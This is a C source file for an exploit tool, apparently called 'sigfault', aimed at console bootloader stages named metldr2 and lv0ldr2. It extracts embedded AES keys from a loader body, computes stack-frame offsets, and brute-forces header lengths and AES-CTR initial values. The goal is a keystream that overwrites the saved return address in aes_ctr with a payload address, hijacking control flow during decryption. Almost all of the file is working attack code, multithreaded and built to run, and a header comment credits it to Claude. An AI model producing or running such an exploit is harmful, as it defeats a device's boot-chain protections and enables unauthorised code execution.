// sigfault v1.0.0
//
// Mae'r Cymraeg yn iaith gwreiddiol Cymru
//
// Mae Cymraeg yn diddorol iawn ac mae'r cyfrifiadur wedi siarad yn naturiol
//
// Nadolig Llawen
//
// sagemono 2026
//
// https://sage.derg.lol/2026/sigfault/
//
// wrap_search.c -- picks the header's data_len, then searches CTR initial
// values for one whose keystream lands the payload address on aes_ctr's
// return slot.
//
//   cc -O3 -maes -pthread -o search_metldr2 wrap_search.c
//   cc -O3 -maes -pthread -o search_lv0ldr2 wrap_search.c -DLV0LDR2
//
// usage: search_<target> <body> [threads]
//
// Written by Claude

#include <immintrin.h>
#include <pthread.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

static const uint32_t STACK_BASE = 0x3DFA0;

#ifdef LV0LDR2
enum { FRAME_MAIN = 0x30, FRAME_RUN = 0x60, FRAME_LOAD = 0x1F0, FRAME_LOADER_LH = 0x0,
       FRAME_AUTH_LH = 0xE0, FRAME_DECRYPT = 0x20, FRAME_AES_CTR = 0x2E0 };
static const uint32_t PART_AREA = 0x30640;
static const uint32_t OLD_LR = 0x00002F2C;
static const uint32_t KEY_AT = 0x23330, IV_AT = 0x23350;
#define BODY_LEN     196528
#define BODY_LEN_STR "196528"
#else
enum { FRAME_MAIN = 0x40, FRAME_RUN = 0x50, FRAME_LOAD = 0x40, FRAME_LOADER_LH = 0x80,
       FRAME_AUTH_LH = 0xD0, FRAME_DECRYPT = 0x20, FRAME_AES_CTR = 0x2E0 };
static const uint32_t PART_AREA = 0xFDD0;
static const uint32_t OLD_LR = 0x00001B44;
static const uint32_t KEY_AT = 0xD750, IV_AT = 0xD770;
#define BODY_LEN     63712
#define BODY_LEN_STR "63712"
#endif

static const uint32_t BASE = PART_AREA + 0x50;
static const uint32_t OFF_RK = 0x20;
enum { NRK = 11 };

static const uint32_t TARGET = 0x3E400;
static const uint32_t STAGING = 0x3E000;
static const uint32_t HEADER_LEN = 0x800;

static const uint8_t SBOX[256] = {
    0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
    0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
    0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
    0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
    0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
    0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
    0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
    0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
    0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
    0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
    0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
    0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
    0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
    0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
    0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
    0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16 };

static uint8_t xtime(uint8_t a)
{
    return (uint8_t)((a << 1) ^ ((a & 0x80) ? 0x1b : 0));
}

static void expand(const uint8_t *key, int nk, int nr, uint8_t rk[][16])
{
    uint8_t w[60][4], t[4], rcon = 1;
    int i, j;

    for (i = 0; i < nk; i++)
        memcpy(w[i], key + 4 * i, 4);
    for (; i < 4 * (nr + 1); i++) {
        memcpy(t, w[i - 1], 4);
        if (i % nk == 0) {
            uint8_t first = SBOX[t[1]];
            t[1] = SBOX[t[2]];
            t[2] = SBOX[t[3]];
            t[3] = SBOX[t[0]];
            t[0] = (uint8_t)(first ^ rcon);
            rcon = xtime(rcon);
        } else if (nk > 6 && i % nk == 4) {
            for (j = 0; j < 4; j++)
                t[j] = SBOX[t[j]];
        }
        for (j = 0; j < 4; j++)
            w[i][j] = (uint8_t)(w[i - nk][j] ^ t[j]);
    }
    for (i = 0; i <= nr; i++)
        for (j = 0; j < 16; j++)
            rk[i][j] = w[4 * i + j / 4][j % 4];
}

static inline __m128i enc_rk(__m128i x, const __m128i rk[NRK])
{
    int r;

    x = _mm_xor_si128(x, rk[0]);
    for (r = 1; r < NRK - 1; r++)        x = _mm_aesenc_si128(x, rk[r]);
    return _mm_aesenclast_si128(x, rk[NRK - 1]);
}

static __m128i dk256[14], dk_last;

static void set_dec256(const uint8_t key[32])
{
    uint8_t ek[15][16];
    __m128i f[15];
    int i;

    expand(key, 8, 14, ek);
    for (i = 0; i < 15; i++)
        f[i] = _mm_loadu_si128((const __m128i *)ek[i]);
    dk256[0] = f[14];
    for (i = 1; i < 14; i++)
        dk256[i] = _mm_aesimc_si128(f[14 - i]);
    dk_last = f[0];
}

static __m128i dec256(__m128i x)
{
    int i;

    x = _mm_xor_si128(x, dk256[0]);
    for (i = 1; i < 14; i++)
        x = _mm_aesdec_si128(x, dk256[i]);
    return _mm_aesdeclast_si128(x, dk_last);
}

static uint32_t be32(const uint8_t *p)
{
    return ((uint32_t)p[0] << 24) | ((uint32_t)p[1] << 16) | ((uint32_t)p[2] << 8) | p[3];
}

static void put_be32(uint8_t *p, uint32_t v)
{
    p[0] = (uint8_t)(v >> 24);
    p[1] = (uint8_t)(v >> 16);
    p[2] = (uint8_t)(v >> 8);
    p[3] = (uint8_t)v;
}

static void put_be64(uint8_t *p, uint64_t v)
{
    int i;

    for (i = 7; i >= 0; i--)
        p[i] = (uint8_t)(v >> (8 * (7 - i)));
}

static int from_hex(const char *s, uint8_t *out, int n)
{
    int i;

    for (i = 0; i < n; i++)
        if (sscanf(s + 2 * i, "%2hhx", &out[i]) != 1)
            return -1;
    return 0;
}

static uint8_t key256[32], iv256[16];
static uint8_t ctr_key[16];
static __m128i rk_init[NRK];
static uint32_t sp_dec, sp_ctr, b_ret, b_rk0, lo_len, hi_len, want_word;
static uint32_t g_start, g_ret;

static int selftest(int verbose)
{
    static const char *k128 = "000102030405060708090a0b0c0d0e0f";
    static const char *k256 = "000102030405060708090a0b0c0d0e0f101112131415161718191a1b1c1d1e1f";
    static const char *pt = "00112233445566778899aabbccddeeff";
    static const char *ct128 = "69c4e0d86a7b0430d8cdb78070b4c55a";
    static const char *ct256 = "8ea2b7ca516745bfeafc49904b496089";
    uint8_t k[32], p[16], c[16], want[16], got[16], rk[11][16];
    int ok = 1, i;

    from_hex(k128, k, 16);
    from_hex(pt, p, 16);
    from_hex(ct128, want, 16);
    expand(k, 4, 10, rk);
    {
        __m128i r[11];
        for (i = 0; i < 11; i++)
            r[i] = _mm_loadu_si128((const __m128i *)rk[i]);
        _mm_storeu_si128((__m128i *)got, enc_rk(_mm_loadu_si128((const __m128i *)p), r));
    }
    ok &= memcmp(got, want, 16) == 0;

    from_hex(k256, k, 32);
    from_hex(pt, want, 16);
    from_hex(ct256, c, 16);
    set_dec256(k);
    _mm_storeu_si128((__m128i *)got, dec256(_mm_loadu_si128((const __m128i *)c)));
    ok &= memcmp(got, want, 16) == 0;
    if (verbose)
        printf("selftest %s\n", ok ? "PASS" : "FAIL");
    return ok;
}

static int trial(const uint8_t iv[16], __m128i *ks_out)
{
    __m128i rk[NRK], ks[8];
    uint8_t cb[16];
    int g, l, need[8];

    for (g = 0; g < (int)NRK; g++)
        rk[g] = rk_init[g];
    memcpy(cb, iv, 16);
    for (g = (int)g_start; g <= (int)g_ret; g++) {
        int hit = 0;
        for (l = 0; l < 8; l++) {
            uint32_t b = (uint32_t)(8 * g + l);
            need[l] = (b >= b_rk0 && b < b_rk0 + NRK) ? 1 : (b == b_ret ? 2 : 0);
        }
        for (l = 0; l < 8; l++) {
            uint32_t b, w, first;
            uint8_t out[16];
            if (!need[l])
                continue;
            b = (uint32_t)(8 * g + l);

            w = be32(iv + 12) + b;
            put_be32(cb + 12, w);
            ks[l] = enc_rk(_mm_loadu_si128((const __m128i *)cb), rk);
            if (need[l] == 2) {
                _mm_storeu_si128((__m128i *)out, ks[l]);
                first = be32(out);
                if (first == want_word) {
                    hit = 1;
                    if (ks_out)
                        *ks_out = ks[l];
                }
            }
        }
        if (hit)
            return 1;
        for (l = 0; l < 8; l++)
            if (need[l] == 1)
                rk[(int)((uint32_t)(8 * g + l) - b_rk0)] =
                    _mm_xor_si128(rk[(int)((uint32_t)(8 * g + l) - b_rk0)], ks[l]);
    }
    return 0;
}

static int nthreads = 1;
static volatile int stop_flag = 0;
static uint64_t found_n = 0;
static pthread_mutex_t found_lock = PTHREAD_MUTEX_INITIALIZER;
static uint64_t trial_limit = 1ULL << 34;

static void iv_of(uint64_t n, uint8_t iv[16])
{
    put_be32(iv, 0x6d74726c);
    put_be32(iv + 4, 0x32332e36);
    put_be64(iv + 8, n);
}

struct job {
    int tid;
    uint64_t tried;
};

static void *worker(void *arg)
{
    struct job *j = (struct job *)arg;
    uint64_t n;
    uint8_t iv[16];

    for (n = (uint64_t)j->tid; n < trial_limit && !stop_flag; n += (uint64_t)nthreads) {
        j->tried++;
        iv_of(n, iv);
        if (trial(iv, NULL)) {
            pthread_mutex_lock(&found_lock);
            if (!stop_flag) {
                found_n = n;
                stop_flag = 1;
            }
            pthread_mutex_unlock(&found_lock);
            return NULL;
        }
    }
    return NULL;
}

int main(int argc, char **argv)
{
    FILE *f;
    uint8_t body[BODY_LEN], c0[16], p0[16];
    uint64_t d;
    uint32_t sp_main, sp_run, sp_load, sp_lh, sp_alh, ctr_len = 0;
    uint8_t iv[16];
    int i, rc = 0;
    pthread_t *th;
    struct job *jobs;
    __m128i v;

    if (argc == 2 && strcmp(argv[1], "--selftest") == 0)
        return selftest(1) ? 0 : 1;
    if (argc < 2 || argc > 3) {
        fprintf(stderr, "usage: %s <metldr2 body file> [threads]\n", argv[0]);
        return 2;
    }
    if (argc == 3)
        nthreads = atoi(argv[2]);
    if (nthreads < 1)
        nthreads = 1;

    f = fopen(argv[1], "rb");
    if (!f || fread(body, 1, sizeof body, f) != sizeof body) {
        fprintf(stderr, "%s: cannot read a " BODY_LEN_STR "-byte body from %s\n", argv[0], argv[1]);
        return 2;
    }
    fclose(f);

    memcpy(key256, body + KEY_AT - 0x400, 32);
    memcpy(iv256, body + IV_AT - 0x400, 16);
    if (!selftest(0)) {
        fprintf(stderr, "%s: selftest FAILED, refusing to search\n", argv[0]);
        return 2;
    }
    set_dec256(key256);

    sp_main = STACK_BASE - FRAME_MAIN;
    sp_run = sp_main - FRAME_RUN;
    sp_load = sp_run - FRAME_LOAD;
    sp_lh = sp_load - FRAME_LOADER_LH;
    sp_alh = sp_lh - FRAME_AUTH_LH;
    sp_dec = sp_alh - FRAME_DECRYPT;
    sp_ctr = sp_dec - FRAME_AES_CTR;
    b_ret = (sp_dec + 0x10 - BASE) / 16;
    b_rk0 = (sp_ctr + OFF_RK - BASE) / 16;
    if ((sp_dec + 0x10 - BASE) % 16 || (sp_ctr + OFF_RK - BASE) % 16 || b_rk0 + NRK > b_ret) {
        fprintf(stderr, "%s: geometry is not block aligned\n", argv[0]);
        return 2;
    }
    g_start = b_rk0 / 8;
    g_ret = b_ret / 8;
    lo_len = (sp_dec + 0x20) - BASE;
    hi_len = STAGING - BASE;
    want_word = OLD_LR ^ TARGET;
    printf("geometry sp_decrypt=0x%X sp_aes_ctr=0x%X block_ret=%u block_rk0=%u groups=%u-%u\n",
           sp_dec, sp_ctr, b_ret, b_rk0, g_start, g_ret);

    memset(c0, 0, 16);
    put_be32(c0 + 4, HEADER_LEN);
    for (d = 0; d < (1ULL << 40); d++) {
        put_be64(c0 + 8, d);
        v = _mm_loadu_si128((const __m128i *)c0);
        v = dec256(v);
        _mm_storeu_si128((__m128i *)p0, v);
        for (i = 0; i < 16; i++)
            p0[i] ^= iv256[i];
        ctr_len = be32(p0 + 4) - 0x50;
        if (ctr_len >= lo_len && ctr_len <= hi_len)
            break;
    }
    if (d == (1ULL << 40)) {
        fprintf(stderr, "%s: no data_len in the window\n", argv[0]);
        return 1;
    }
    memcpy(ctr_key, p0, 16);
    {
        uint8_t rk[11][16];
        expand(ctr_key, 4, 10, rk);
        for (i = 0; i < (int)NRK; i++)
            rk_init[i] = _mm_loadu_si128((const __m128i *)rk[i]);
    }
    printf("length data_len=0x%llX ctr_len=0x%X\n", (unsigned long long)d, ctr_len);

    th = calloc((size_t)nthreads, sizeof *th);
    jobs = calloc((size_t)nthreads, sizeof *jobs);
    for (i = 0; i < nthreads; i++) {
        jobs[i].tid = i;
        pthread_create(&th[i], NULL, worker, &jobs[i]);
    }
    for (i = 0; i < nthreads; i++)
        pthread_join(th[i], NULL);
    if (!stop_flag) {
        fprintf(stderr, "%s: no initial value in %llu trials\n", argv[0],
                (unsigned long long)trial_limit);
        return 1;
    }
    iv_of(found_n, iv);
    if (!trial(iv, NULL)) {
        fprintf(stderr, "%s: the found initial value does not repeat\n", argv[0]);
        return 1;
    }
    printf("iv ");
    for (i = 0; i < 16; i++)
        printf("%02x", iv[i]);
    printf("\n");
    free(th);
    free(jobs);
    return rc;
}
